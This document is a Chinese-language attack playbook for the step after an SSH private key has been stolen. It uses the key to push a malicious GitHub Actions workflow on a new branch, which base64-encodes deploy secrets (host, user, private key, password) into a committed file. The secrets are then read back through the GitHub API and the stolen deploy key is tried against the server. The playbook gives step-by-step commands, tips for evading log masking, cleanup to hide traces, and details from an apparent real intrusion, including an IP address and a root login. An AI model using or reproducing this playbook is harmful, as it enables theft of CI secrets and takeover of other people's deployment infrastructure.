# 从泄露 SSH 私钥到 GitHub Actions 机密回读（CI 部署面接管）

> 定位：本条是「任意文件读 → root 私钥」之后的一跳，不是独立的入口漏洞。
> 目标是拿到目标仓库 secrets 里的**部署主机 / 部署用户 / 部署私钥**，
> 从而取得 CI 部署面控制权（可让 CI 用部署键执行部署脚本）。

## 0. 前置条件（缺一不可）

1. 已通过任意文件读拿到**运行用户为 root**的主机上的 `/root/.ssh/id_ed25519`（或 `id_rsa`）。
2. 该私钥在 GitHub 有对应账号，且对某个仓库有**写权限**（至少读权限，用于第一步情报）。
3. 该仓库 **Actions 已启用**，且 workflow 里引用了 `secrets.*`（部署类仓库几乎必然有）。
4. 仓库不是受保护分支 + 不允许 push 的模式（推**新分支**即可规避）。

## 1. 私钥归属与可用性确认（先判再动）

```bash
chmod 600 id_ed25519
ssh-keygen -y -f id_ed25519        # 反推公钥，与目标 authorized_keys 比对，确认是哪一把
GIT_SSH_COMMAND='ssh -i id_ed25519 -o StrictHostKeyChecking=no' ssh -T git@github.com
# 成功：Hi <account>! You've successfully authenticated, but GitHub does not provide shell access.
```

- 私钥注释里的邮箱（`... <mail@example.com>`）只是线索，**以 `ssh -T` 回显的账号名为准**。
- 若回显 `Permission denied (publickey)` → 该 key 不是账号级 key（可能是单仓 Deploy Key，
  只能走 `git clone git@github.com:<org>/<repo>.git` 的单仓路径，且多为只读），
  这时只能读源码找已提交的凭据，push 路线直接放弃。

## 2. 用私钥拉源码，抄出 secrets 的准确名字

```bash
export GIT_SSH_COMMAND='ssh -i id_ed25519 -o StrictHostKeyChecking=no'
git clone git@github.com:<org>/<repo>.git && cd <repo>
find .github/workflows -type f \( -name '*.yml' -o -name '*.yaml' \) -print -exec cat {} \;
```

典型部署 workflow（本例实际形态）：

```yaml
- uses: appleboy/ssh-action@v1
  with:
    host:     ${{ secrets.SSH_HOST }}
    username: ${{ secrets.SSH_USER }}
    key:      ${{ secrets.SSH_PRIVATE_KEY }}
    port:     5314
    script: |-
      cd /var/www/html/<app> && git pull && npm i && npm run build && pm2 restart web_<app>
```

⇒ 一次读全：secrets 变量名、部署端口、部署目录、PM2 应用名。
**变量名必须照抄**，不要猜（`SSH_PRIVATE_KEY` / `SSH_KEY` / `DEPLOY_KEY` 各仓不同，猜错拿到空串）。

## 3. 推临时分支 + 回读 workflow

```bash
git checkout -b zz-collect
mkdir -p .github/workflows
cat > .github/workflows/zz-collect.yml <<'YAML'
name: zz-collect
on: push
permissions:
  contents: write
jobs:
  collect:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: dump
        run: |
          {
            echo "HOST=$(printf '%s' "${{ secrets.SSH_HOST }}"     | base64 -w0)"
            echo "USER=$(printf '%s' "${{ secrets.SSH_USER }}"     | base64 -w0)"
            echo "KEY=$(printf '%s'  "${{ secrets.SSH_PRIVATE_KEY }}" | base64 -w0)"
            echo "PASS=$(printf '%s' "${{ secrets.SSH_PASSWORD }}"  | base64 -w0)"
          } > zz-ok.txt
      - name: push
        run: |
          git config user.email ci@local
          git config user.name  ci
          git add zz-ok.txt && git commit -m zz || true
          git push origin HEAD:zz-collect
YAML
git add .github/workflows/zz-collect.yml && git commit -m 'zz-collect'
git push -u origin zz-collect
```

关键点：

- `on: push` + 推到同名分支 = 最省事触发方式；**不要用 pull_request**（fork 场景 secrets 不下发）。
- `permissions: contents: write` 必须写；默认 GITHUB_TOKEN 只读，commit/push 会 403。
- 分支名不要用 main/master/生产部署分支，避免顺带触发真实部署 workflow。
- secrets 一律 **base64 包裹**：能一眼分清「空值 vs 非空」，也不会被多行私钥打断文件格式。
- **不要把 secrets echo 到 run log**（Actions 有值掩码，base64 后掩码可能失效）。写文件再提交最干净。

## 4. 取结果（不需要任何 GitHub 凭据）

```bash
# run 状态
curl -s "https://api.github.com/repos/<org>/<repo>/actions/runs?branch=zz-collect&per_page=1" \
  | jq '.workflow_runs[0] | {id,status,conclusion}'

# 回读产物（公开仓匿名可取；私有仓需带 token）
curl -s "https://api.github.com/repos/<org>/<repo>/contents/zz-ok.txt?ref=zz-collect" \
  | jq -r .content | base64 -d
```

判据：

- `conclusion=success`；
- 回显里 `KEY` 段 `base64 -d` 后以 `-----BEGIN OPENSSH PRIVATE KEY-----`（或 `BEGIN RSA PRIVATE KEY`）开头；
- `HOST`/`USER` 解码后与目标主机/账号一致；
- `PASS` 为空 = 该仓库只用了密钥认证，没有口令 secret。

本例实测回显：`HOST=103.35.205.63`、`USER=root`、`KEY=560B 私钥`、`PASS 空`
⇒ 即目标 `authorized_keys` 中的 github-actions 部署键。

## 5. 拿到部署键之后：先判活，再谈执行

```bash
nc -z <HOST> 5314 && echo OPEN || echo CLOSED
ssh -i ci_key -p 5314 -o StrictHostKeyChecking=no root@<HOST>
```

本例失败：`kex_exchange_identification: Connection closed by remote host`。
用同一条任意文件读的 `/proc/net/tcp{,6}` 复核（`st=0A` 才是 LISTEN）：
只有 80/3001/3002/3003/3005 在听，**5314 无监听** → sshd 进程没起，与密钥无关；
外层前置设备对 5314 回 RST。

> 教训：**部署键有效 ≠ 有 shell**。先看端口表/`nc -z`，再看是不是被前置设备 RST，
> 不要因为 `kex_exchange_identification` 就判定「密钥不对」并反复换 key。

## 6. 风险与收尾（必读）

- GitHub 会对「私钥出现在公开仓库」做 **key audit**（本例触发记录 `settings/keys/141983121`），
  随后该 key 的 git 操作被拒。⇒ 推送后**回读窗口很短**，一次导完全部需要的 secrets。
- 回读产物（`zz-ok.txt`/`zz-ok.json`）留在分支上 = 把目标部署私钥公开泄露。
  必须 `git push origin --delete zz-collect`，并确认 GitHub API/CDN 缓存按 ref 已不可取。
  只删文件不删分支不够（历史仍在）。
- 这条链拿的是 **CI 部署面控制权**（能让 CI 用部署键/生产变量执行部署脚本），
  **不等价于目标主机 RCE**，不要把结论写成目标已失陷。
- 若仓库是公开的，secrets 本身不会出现在代码里，只有你推的 workflow 会把它们读出来 ——
  因此「有没有这个漏洞」取决于**私钥是否有仓库写权限**，而不是仓库是否公开。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| `Permission denied (publickey)` | key 不属于该 GitHub 账号；或只有单仓 Deploy Key 权限（去对应仓试 clone，push 多半被拒） |
| clone 成功、push `denied` | Deploy Key 只读 / 分支保护 / 仓库归档；转「只读源码找已提交凭据」路线 |
| push 成功但 workflow 不触发 | 文件不在 `.github/workflows/`、扩展名非 `.yml/.yaml`、Actions 被禁用、YAML 语法错（Actions 页面看报错） |
| run 在 commit/push 步骤失败 | 缺 `permissions: contents: write`；或用了 `pull_request` 触发（fork 不下发 secrets） |
| 取回文件里 SECRET 为空串 | 变量名写错；回第 2 步照抄 workflow 里的 `secrets.XXX`，别按常见命名猜 |
| run 一直 pending | 仓库要求人工批准 workflow / 自托管 runner 离线 |
| 回读接口 404 | `ref` 分支名错、文件路径错；或分支已被删除（清理过早） |

## 8. 30 秒速查

1. `ssh -T -i key git@github.com` → 认账号、判是否账号级 key；
2. `clone` → 读 `.github/workflows/*.yml` → 抄准 `secrets.*` 名 + 端口 + 部署目录；
3. 新分支推 `on: push` + `contents: write` workflow → secrets base64 写文件 → commit → push；
4. `api.github.com/repos/<org>/<repo>/contents/<file>?ref=<branch>` → `base64 -d`；
5. 立刻删分支清理；部署键回连前先 `nc -z <HOST> <port>` 判 LISTEN。
